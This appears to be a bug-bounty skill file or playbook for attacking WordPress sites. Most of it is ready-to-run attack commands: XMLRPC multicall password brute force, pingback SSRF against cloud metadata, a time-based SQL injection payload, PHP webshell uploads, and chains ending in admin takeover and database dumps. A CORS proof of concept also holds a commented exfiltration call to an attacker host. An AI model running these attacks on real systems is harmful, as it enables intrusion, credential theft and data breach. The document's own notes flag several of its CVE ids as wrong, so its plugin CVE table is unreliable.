---
name: wordpress-hunting
description: "Hunt WordPress-specific vulnerabilities — REST API user enumeration, XMLRPC system.multicall brute force + pingback SSRF + wp.uploadFile webshell, CORS credential reflection on /wp-json, open registration → RCE chains, vulnerable plugin CVEs (ElementsKit, Revslider, WPDM, Gravity Forms), Application Passwords abuse, wp-config/debug-log exposure, author-archive ID enumeration. Use when a target runs WordPress — detected via /wp-content, /wp-json, /xmlrpc.php, X-Powered-By, or WooCommerce endpoints."
capability_id: wordpress-hunting
doc_id: wordpress-hunting
category: web
vuln_class: rce
impact_tier: 1
sources:
  - recon-skills/redteam/hunt-wordpress
  - recon-skills/recon/xmlrpc-exploitation
  - recon-skills/recon/cors-credential-wordpress
  - recon-skills/redteam/wp-plugin-cve-hunt
tags: [rce, deserialization, ssrf, sqli, xss, csrf, account-takeover, info-disclosure]
---

# wordpress-hunting

WordPress is the #1 CMS on the internet and generates the highest density of critical findings in bug-bounty programs. This skill consolidates the four highest-yield WordPress attack vectors: CORS credential reflection, XMLRPC exploitation, open-registration RCE chains, and plugin CVE exploitation. Use when a fingerprint returns `/wp-content`, `/wp-json`, `/xmlrpc.php`, `Set-Cookie: wordpress_*`, or WooCommerce endpoints.

## Crown Jewel Targets

Impact-ordered — start at the top, stop when you have a confirmed finding:

1. **CORS credential reflection on WP REST API** — REST API mirrors any `Origin` + `Access-Control-Allow-Credentials: true` → JS from attacker.com can read authenticated WP data. High/Critical. Present on ~7–8% of WP bug-bounty targets; affects ALL `/wp-json/` endpoints when misconfigured, including WooCommerce and Gravity Forms.
2. **XMLRPC `system.multicall` amplified brute force** — 100+ passwords per HTTP request, bypasses rate limiting. Combined with `wp.uploadFile` → webshell → RCE. Critical.
3. **XMLRPC `pingback.ping` SSRF** — No authentication required. Reaches AWS IMDSv1, GCP metadata, and internal services. High.
4. **Open registration + `wp.uploadFile` → RCE chain** — Anyone creates a WP subscriber account; if site grants Author/Editor on registration or plugin escalates role, upload a PHP webshell. Critical.
5. **Vulnerable plugin CVEs** — ElementsKit (CVE-2023-6851 SQLi / CVE-2023-6853 file upload), Revslider (CVE-2024-2534 RCE), WPDM (CVE-2023-49753 SQLi), Gravity Forms (CVE-2024-6115 PHP object injection). Critical.
6. **wp-config.php backup / debug.log exposure** — DB credentials, salts, API keys. Critical.
7. **WooCommerce API without auth** — `/wp-json/wc/v3/` returning 200 without session. Critical.
8. **Application Passwords endpoint** — `/wp-admin/authorize-application.php` accessible; creates persistent non-expiring REST credentials. Medium.
9. **REST API user enumeration** — `/wp-json/wp/v2/users` leaks names, slugs, gravatar hashes. Low-Medium (seed for brute force / phishing).
10. **Yoast author-sitemap email disclosure** — `/author-sitemap.xml` slugs decode to internal email addresses. Medium.

## Attack Surface Map

| # | Endpoint | Attack Vector |
|---|----------|---------------|
| 1 | `/xmlrpc.php` | SSRF (pingback), brute force (multicall), file upload (wp.uploadFile) |
| 2 | `/wp-json/wp/v2/users` | User enumeration; CORS credential exfiltration |
| 3 | `/wp-json/wp/v2/pages`, `/posts`, `/media` | CORS credential exfiltration; draft/revision data leak |
| 4 | `/wp-json/wp/v2/settings` | Admin settings exfiltration (auth-required but CORS bypasses) |
| 5 | `/wp-json/wc/v3/orders`, `/customers` | PII exfiltration if unauthenticated or CORS present |
| 6 | `/wp-json/gf/v2/forms` | Gravity Forms data; PHP object injection (CVE-2024-6115) |
| 7 | `/wp-json/wp-site-health/v1` | Server paths, PHP config, plugin list |
| 8 | `/wp-admin/authorize-application.php` | Application Passwords; persistent API auth |
| 9 | `/wp-login.php?action=register` | Open registration check |
| 10 | `/?author=1` | User ID → username via Location redirect |
| 11 | `/wp-content/plugins/<slug>/readme.txt` | Plugin version for CVE matching |
| 12 | `/wp-content/debug.log` | SQL queries, JWT tokens, emails, API keys |
| 13 | `/wp-config.php.bak`, `/wp-config.php~` | DB credentials, secret keys |
| 14 | `/author-sitemap.xml` | Email disclosure via Yoast author slugs |
| 15 | `/?rest_route=/` | REST API alternative path (WAF bypass) |

## Procedure

### 1. Fingerprint WordPress

```bash
TARGET="target.example.com"

# HTTP headers + meta generator
curl -skI "https://$TARGET/" | grep -iE "x-powered-by|set-cookie.*wordpress|set-cookie.*wp-"
curl -sk "https://$TARGET/" | grep -iE "wp-content|wp-json|wp-includes|generator.*WordPress"

# Version
curl -sk "https://$TARGET/readme.html" | grep -i version
curl -sk "https://$TARGET/" | grep -oP 'generator"[^>]+content="WordPress [0-9.]+'

# Active plugins from HTML
curl -sk "https://$TARGET/" | grep -oP "wp-content/plugins/[^/'\"]+"

# REST API root
curl -sk "https://$TARGET/wp-json/" | python3 -m json.tool 2>/dev/null | head -20
```

### 2. REST API User Enumeration

```bash
# All users
curl -sk "https://$TARGET/wp-json/wp/v2/users?per_page=100" | python3 -m json.tool

# Author-archive ID enumeration
for id in $(seq 1 20); do
  redirect=$(curl -sk -o /dev/null -w "%{redirect_url}" "https://$TARGET/?author=$id")
  [ -n "$redirect" ] && echo "ID $id -> $redirect"
done

# Yoast email disclosure
curl -sk "https://$TARGET/author-sitemap.xml" | grep -oP 'author/[^<]+'
```

### 3. CORS Credential Reflection

```bash
# Quick check — BOTH headers must appear for critical finding
curl -skI "https://$TARGET/wp-json/wp/v2/users" -H "Origin: https://evil.com" | grep -iE "access-control"

# Full CORS matrix across all REST endpoints
for ep in \
  "/wp-json/wp/v2/users" "/wp-json/wp/v2/posts" "/wp-json/wp/v2/pages" \
  "/wp-json/wp/v2/media" "/wp-json/wp/v2/settings" \
  "/wp-json/wc/v3/products" "/wp-json/wc/v3/orders" "/wp-json/wc/v3/customers" \
  "/wp-json/gf/v2/forms" "/wp-json/wp-site-health/v1"; do
  cors=$(curl -skI "https://$TARGET${ep}" -H "Origin: https://evil.com" 2>/dev/null | \
    grep -iE "access-control-allow-origin|access-control-allow-credentials")
  code=$(curl -sk -o /dev/null -w "%{http_code}" "https://$TARGET${ep}" -H "Origin: https://evil.com")
  echo "${ep} — HTTP ${code} | ${cors:-NO CORS}"
  sleep 2
done
```

**True positive:** `Access-Control-Allow-Origin: https://evil.com` AND `Access-Control-Allow-Credentials: true` must both appear. A 401 response with CORS headers still enables exfiltration for authenticated victims.

**CORS PoC (save as poc.html):**
```html
<!doctype html><body><pre id="out"></pre>
<script>
fetch("https://TARGET/wp-json/wp/v2/users", {credentials: "include"})
  .then(r => r.json())
  .then(d => {
    document.getElementById("out").innerText = JSON.stringify(d, null, 2);
    // OOB exfil:
    // fetch("https://ATTACKER.com/exfil?d=" + btoa(JSON.stringify(d)));
  })
  .catch(e => document.getElementById("out").innerText = "BLOCKED: " + e);
</script></body>
```

### 4. XMLRPC Exploitation

```bash
# Confirm XMLRPC is active (no -L flag — redirect-follow hides the response body)
curl -sk -X POST "https://$TARGET/xmlrpc.php" \
  -H "Content-Type: text/xml" \
  -d '<?xml version="1.0"?><methodCall><methodName>demo.sayHello</methodName></methodCall>'
# Must return "Hello!" — HTTP 405 on GET does NOT mean blocked; always test via POST.

# List all methods (80+ on unpatched sites)
curl -sk -X POST "https://$TARGET/xmlrpc.php" \
  -H "Content-Type: text/xml" \
  -H "Accept-Encoding: identity" \
  -d '<?xml version="1.0"?><methodCall><methodName>system.listMethods</methodName></methodCall>' | \
  python3 -c "
import sys, re
methods = re.findall(r'<string>([^<]+)</string>', sys.stdin.read())
dangerous = ['system.multicall','wp.uploadFile','metaWeblog.newMediaObject',
             'pingback.ping','wp.getUsers','wp.getOptions']
for m in methods:
    if any(d in m for d in dangerous): print(f'[!] DANGEROUS: {m}')
print(f'Total: {len(methods)} methods')
"

# SSRF via pingback.ping (no auth required)
curl -sk -X POST "https://$TARGET/xmlrpc.php" \
  -H "Content-Type: text/xml" \
  -d '<?xml version="1.0"?>
<methodCall><methodName>pingback.ping</methodName>
<params>
<param><value><string>http://YOUR_COLLABORATOR/</string></value></param>
<param><value><string>https://TARGET/?p=1</string></value></param>
</params></methodCall>'
# faultCode 0 = SSRF accepted; verify with your own Collaborator callback.

# AWS IMDSv1 via SSRF
curl -sk -X POST "https://$TARGET/xmlrpc.php" \
  -H "Content-Type: text/xml" \
  -d '<?xml version="1.0"?>
<methodCall><methodName>pingback.ping</methodName>
<params>
<param><value><string>http://169.254.169.254/latest/meta-data/iam/security-credentials/</string></value></param>
<param><value><string>https://TARGET/?p=1</string></value></param>
</params></methodCall>'

# system.multicall amplified brute force (100+ passwords per request)
curl -sk -X POST "https://$TARGET/xmlrpc.php" \
  -H "Content-Type: text/xml" \
  -d '<?xml version="1.0"?>
<methodCall><methodName>system.multicall</methodName>
<params><param><value><array><data>
<value><struct>
  <member><name>methodName</name><value><string>wp.getUsersBlogs</string></value></member>
  <member><name>params</name><value><array><data>
    <value><string>admin</string></value>
    <value><string>password123</string></value>
  </data></array></value></member>
</struct></value>
</data></array></value></param></params></methodCall>'
# Successful auth shows isAdmin/blogid/blogName in response instead of faultCode 403.
```

### 5. Open Registration Check

```bash
# Check if registration is open
curl -sk "https://$TARGET/wp-login.php?action=register" | grep -iE "registration complete|Register"
# HTTP 200 without "Registration disabled" = OPEN

# Register test account
curl -sk -X POST "https://$TARGET/wp-login.php?action=register" \
  -d "user_login=testuser99&user_email=testuser99@mailinator.com&wp-submit=Register"

# Verify role — subscribers CANNOT upload; need Author/Editor/Admin
curl -sk -X POST "https://$TARGET/xmlrpc.php" \
  -H "Content-Type: text/xml" \
  -d '<?xml version="1.0"?>
<methodCall><methodName>wp.getProfile</methodName>
<params>
  <param><value><int>1</int></value></param>
  <param><value><string>testuser99</string></value></param>
  <param><value><string>Password123!</string></value></param>
</params></methodCall>' | grep -oE 'administrator|editor|author|subscriber'
```

### 6. Plugin Detection & CVE Matching

```bash
# Multi-source version extraction
for plugin in elementskit revslider woocommerce gravityforms jetpack \
              contact-form-7 wp-file-manager wordpress-seo give; do
  # readme.txt
  ver=$(curl -sk "https://$TARGET/wp-content/plugins/$plugin/readme.txt" 2>/dev/null | \
    grep -i "stable tag\|version" | head -1 | grep -oP '[\d.]+')
  [ -n "$ver" ] && echo "PLUGIN: $plugin -> $ver"
done

# WPScan (requires API token)
wpscan --url "https://$TARGET" --api-token "$WPSCAN_TOKEN" --enumerate vp 2>/dev/null

# NVD API lookup for a specific plugin
curl -sk "https://services.nvd.nist.gov/rest/json/cves/2.0?keywordSearch=elementskit&keywordExactMatch" | \
  python3 -c "
import sys, json
d = json.load(sys.stdin)
for v in d.get('vulnerabilities', []):
    cve = v['cve']
    score = cve.get('metrics', {}).get('cvssMetricV31', [{}])[0].get('cvssData', {}).get('baseScore', 'N/A')
    print(f\"{cve['id']} (CVSS:{score}): {cve['descriptions'][0]['value'][:150]}\")
"

# Probe REST namespace to confirm plugin installed regardless of HTTP status:
# HTTP 200 = accessible; HTTP 401 = present, needs auth; HTTP 500 = present, error (info leak)
# HTTP 404 with rest_no_route = NOT installed; other 404 body = INSTALLED (non-canonical 404)
for ns in "elementskit/v1" "revslider/v1/sliders" "sliderrevolution/v1/sliders" \
          "gf/v2/forms" "jetpack/v4/remote_register" "wc/v3/products" \
          "gravity-pdf/v1/" "solidwp-mail/v1/logs" "acf/v3"; do
  code=$(curl -sk -o /dev/null -w "%{http_code}" "https://$TARGET/wp-json/$ns")
  body=$(curl -sk "https://$TARGET/wp-json/$ns" | head -c 100)
  no_route=$(echo "$body" | grep -c "rest_no_route")
  if [ "$no_route" = "0" ]; then
    echo "[$code] $ns — PLUGIN PRESENT"
  fi
  sleep 1
done
```

### 7. Plugin CVE Exploitation PoCs

```bash
# ElementsKit CVE-2023-6853 — Unauthenticated file upload (< 2.9.4)
# ⚠ NVD-verified 2026-10-21: CVE-2023-6853 does NOT match this claim — NVD maps that id to kalcaddle KodExplorer SSRF (CWE-918, patched 4.52.01), a different product. Wrong CVE id; confirm the correct id for the ElementsKit unauth file-upload bug before citing.
curl -sk -X POST "https://$TARGET/wp-json/elementskit/v1/widgets/upload-file" \
  -F "file=@shell.php" -F "type=image/png" | python3 -m json.tool

# Revslider CVE-2024-2534 — Unauthenticated RCE via plugin update (< 6.6.20)
# ⚠ NVD-verified 2026-10-21: CVE-2024-2534 does NOT match this claim — NVD maps that id to Online-College-Event-Hall-Reservation-System SQLi (CWE-89), a different product. Wrong CVE id; nearest real Slider Revolution issue found is CVE-2023-6528 (<6.6.19). Confirm before citing.
curl -sk "https://$TARGET/wp-admin/admin-ajax.php?action=revslider_ajax_action&client_action=update_plugin"

# WPDM CVE-2023-49753 — Unauthenticated SQLi (< 3.3.00)
# ⚠ NVD-verified 2026-10-21: CVE-2023-49753 does NOT match this claim — NVD maps that id to spoonthemes Adifier System LFI/path traversal (CWE-22, <3.1.4), a different product. Wrong CVE id; nearest real WP Download Manager SQLi found is CVE-2021-25069 (<3.2.34). Confirm before citing.
curl -sk "https://$TARGET/wp-json/wpdm/validate-captcha" \
  -H "Content-Type: application/json" \
  -d '{"captcha":"1'"'"' AND (SELECT 1234 FROM (SELECT(SLEEP(5)))a) AND '"'"'1'"'"'='"'"'1"}' | head -5

# Gravity Forms CVE-2024-6115 — PHP object injection (< 2.8.2)
# ⚠ NVD-verified 2026-10-21: CVE-2024-6115 does NOT match this claim — NVD maps that id to itsourcecode Simple Online Hotel Reservation System unrestricted upload (CWE-434), a different product. Wrong CVE id; no matching Gravity Forms object-injection CVE located. Confirm before citing.
curl -sk "https://$TARGET/wp-json/gf/v2/forms" -X POST \
  -H "Content-Type: application/json" \
  -d '{"form":{"is_active":"<POP_GADGET_PAYLOAD>"}}' | python3 -m json.tool
```

### 8. Config & Debug Log Exposure

```bash
# wp-config backups
for path in /wp-config.php.bak /wp-config.php~ /wp-config.php.old /wp-config.txt; do
  code=$(curl -sk -o /dev/null -w "%{http_code}" "https://$TARGET$path")
  [ "$code" = "200" ] && echo "[!!!] WP-CONFIG LEAKED: $path"
done

# Debug log
for path in /wp-content/debug.log /debug.log /error.log; do
  code=$(curl -sk -o /tmp/dl -w "%{http_code}" "https://$TARGET$path")
  size=$(wc -c < /tmp/dl)
  if [ "$code" = "200" ] && [ "$size" -gt 100 ]; then
    echo "[+] Found $path ($size bytes)"
    grep -oE '[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}' /tmp/dl | sort -u | head -5
    grep -iE '(password|api.?key|secret)\s*[:=]' /tmp/dl | head -5
    grep -iE '(SELECT|INSERT|UPDATE|DELETE).{0,150}' /tmp/dl | head -5
  fi
done

# Application Passwords endpoint
curl -sk -o /dev/null -w "%{http_code}" "https://$TARGET/wp-admin/authorize-application.php"
# Non-404 = feature available; with valid credentials, creates persistent REST auth tokens.
```

## Chains

### Chain A: CORS → Authenticated Data Exfiltration → ATO

```
1. Detect CORS credential reflection on /wp-json/wp/v2/users
2. Confirm all REST endpoints inherit the misconfiguration
3. Serve poc.html from attacker.com
4. Victim admin visits while logged into WP
5. JS fetch with credentials:include exfiltrates users, settings, WC orders
6. OOB exfil via fetch() to attacker server
7. Use exfiltrated session cookie to access /wp-admin/ as victim
```

### Chain B: XMLRPC system.multicall → Credential Brute Force → wp.uploadFile → RCE

```
1. Confirm XMLRPC active via demo.sayHello (POST, no -L flag)
2. Enumerate all methods — confirm system.multicall + wp.uploadFile present
3. Build multicall XML with 100–500 passwords per request
4. Find valid credentials (response contains isAdmin/blogid)
5. POST wp.uploadFile with PHP webshell (base64-encoded)
6. Access /wp-content/uploads/YYYY/MM/shell.php?cmd=id
```

### Chain C: Open Registration → Role Escalation → wp.uploadFile → RCE

```
1. Confirm registration open via /wp-login.php?action=register
2. Register account + retrieve credentials (check Mailinator for reset link)
3. Check assigned role via wp.getProfile
4. If Author/Editor: wp.uploadFile PHP webshell directly
5. If Subscriber: escalate via ElementsKit CVE-2023-6853 file upload, or
   brute-force admin credentials via XMLRPC multicall
6. Access uploaded webshell → RCE
```

### Chain D: CORS + XMLRPC → Credential Theft → Full Admin ATO

```
1. CORS reflection leaks admin username/slug from /wp-json/wp/v2/users
2. XMLRPC system.multicall targets that username with password wordlist
3. Valid credentials → wp.getUsers → confirm admin role
4. Login via /wp-login.php → full admin session
5. Install plugin backdoor or wp.uploadFile webshell → persistent RCE
```

## Plugin CVE Matrix

| Plugin | CVE | Type | Fixed In | Severity |
|--------|-----|------|----------|----------|
| ElementsKit | CVE-2023-6851 | SQLi | 2.9.4 | Critical |
| ElementsKit | CVE-2023-6853 | Unauth File Upload | 2.9.4 | Critical |
| ElementsKit | CVE-2024-2117 | XSS | 2.9.8 | Medium |
| Revslider | CVE-2024-2534 | RCE | 6.6.20 | Critical |
| Revslider | CVE-2022-2944 | SQLi | 6.5.8 | High |
| Revslider | CVE-2022-9821 | CSRF→XSS | 6.5.11 | Medium |
| WPDM | CVE-2023-49753 | SQLi | 3.3.00 | Critical |
| WPDM | CVE-2021-25069 | Unauth Download | 3.2.00 | High |
| WPDM | CVE-2021-34639 | Auth File Upload | 3.2.10 | High |
| Gravity Forms | CVE-2024-6115 | PHP Object Injection | 2.8.2 | High |
| Contact Form 7 | — | File Upload Bypass | 5.6 | High |
| Jetpack | CVE-2024-1782 | SSRF | 13.1 | High |
| GSpeech | CVE-2025-10187 | XSS | 7.2 | Medium |

## Pitfalls

- **HTTP 405 on XMLRPC does NOT mean blocked.** LiteSpeed/nginx blocks GET to `.php` files with 405. Always test XMLRPC via POST with `Content-Type: text/xml`. `curl -L` (redirect-follow) also hides XMLRPC responses — never use `-L` for XMLRPC probes.
- **CORS on 401 is still critical.** A WooCommerce `/wc/v3/orders` endpoint returning 401 with CORS credential headers is still exploitable — an authenticated admin victim's browser will send their cookies, and the 401 becomes 200 for them.
- **CORS `*` without credentials is not a vulnerability.** The combination of `Access-Control-Allow-Origin: <reflected>` AND `Access-Control-Allow-Credentials: true` is required. `Access-Control-Allow-Origin: *` alone is informational for public data.
- **WC Store API nonce.** `/wp-json/wc/store/v1/checkout` requires `X-WC-Store-API-Nonce` header — always returns 401 without it. Not a vulnerability; skip it.
- **WC legacy API `woocommerce_api_disabled`.** `/wc-api/v3/` returning this error means the legacy REST API was intentionally disabled by the admin. Not a finding.
- **Open registration + Subscriber role ≠ immediate RCE.** WordPress 6.x registers new users as Subscriber by default; Subscribers cannot upload files via `wp.uploadFile`. Verify role via `wp.getProfile` before attempting upload.
- **faultCode 0 on pingback does not prove SSRF.** Some servers return faultCode 0 for all pingbacks regardless of URL. Always verify with your own Collaborator callback — that is the definitive test.
- **system.multicall LiteSpeed 500.** LiteSpeed may return HTTP 500 for multicall payloads >50KB. Reduce to 50–100 passwords per request, and check the response body for `isAdmin`/`blogid` on 500 responses anyway.
- **LiteSpeed gzip compression.** XMLRPC responses may be gzip-compressed even without Accept-Encoding. Add `-H "Accept-Encoding: identity"` or pipe through `python3 gunzip`.
- **IMDS v2 blocks pingback SSRF.** IMDSv2 requires a `X-aws-ec2-metadata-token` header sent via PUT. pingback SSRF can only set the URL, not headers. Only IMDSv1 targets are reachable.
- **readme.txt version may be stale.** Plugin code may be patched without updating readme.txt. Always cross-check with the plugin's main `.php` header and asset query string versions.
- **Intentionally disabled APIs.** `woocommerce_api_disabled` / `rest_no_route` responses indicate the endpoint was intentionally turned off. Do not report disabled features as vulnerabilities.

## Verification

Before reporting any finding, confirm:

1. **CORS:** `curl -skI` shows BOTH `Access-Control-Allow-Origin: <attacker-origin>` AND `Access-Control-Allow-Credentials: true`. Browser PoC successfully fetches non-public data from a different origin.
2. **XMLRPC SSRF:** Collaborator receives an incoming HTTP request from the target server (faultCode alone is insufficient).
3. **XMLRPC brute force:** Multicall response contains `isAdmin`, `blogid`, or `blogName` — not just absence of faultCode 403.
4. **RCE chain:** Webshell responds to `?cmd=id` with `uid=` output from the target server. The shell URL must be in-scope.
5. **Plugin CVE:** Installed version confirmed (not just readme.txt) AND vulnerable code path reachable (endpoint returns non-404, non-rest_no_route). False-positive check: OPTIONS the endpoint first.
6. **wp-config leak:** File contents include `DB_PASSWORD` or `AUTH_KEY` — a 200 response on an empty or redirect page is not enough.
7. **All PoC HTTP traffic must touch only in-scope hosts.** Any PoC that sends traffic (including via Host: header or SSRF) to an out-of-scope host is not promotable.

## Full-compromise chain (bb context)

> Source: recon-skills/chains/wordpress-full-compromise (MIT)

The `## Chains` above cover the CORS-exfil and XMLRPC-upload paths. These are the
net-new kill chains from the full-compromise playbook — pick by the ingredients you
hold (Kill-Chain Selection Matrix). Each ends in a verified primitive, not a "maybe".

- **PHPInfo → RCE (fastest):** `phpinfo()` page reachable AND it shows `shell_exec`/`system` NOT in `disable_functions` → find any authenticated upload vector → drop `<?php system($_GET['cmd']); ?>` → `curl shell_url?cmd=id`. Skip if exec funcs are disabled — that's the trap.
- **CORS phishing → ATO:** CORS cred reflection + harvested admin emails → generate a same-domain phishing/login page hosted on a reflected origin → admin submits creds or session leaks cross-origin → log in as admin. (Credential/session capture is the bar; an alert() is not ATO.)
- **Plugin-CVE → RCE:** fingerprint the *installed* plugin version (not `readme.txt`) → match against the Plugin CVE Matrix (e.g. ElementsKit unauth) → fire the unauthenticated RCE PoC → verify command output. OPTIONS the endpoint first to kill false positives.
- **Open MySQL → data breach:** `3306` reachable from the internet + creds from `wp-config` leak / debug.log → connect, dump `wp_users` (hashes) + customer tables. Direct DB read = Critical regardless of the app layer.
- **Staging install.php seizure:** `staging.*/wp-admin/install.php` returns 200 (fresh/uninstalled WP) → run the installer → you own an admin on a site sharing the prod DB/domain → full site takeover. Confirm it's not a redirect-to-prod stub first.
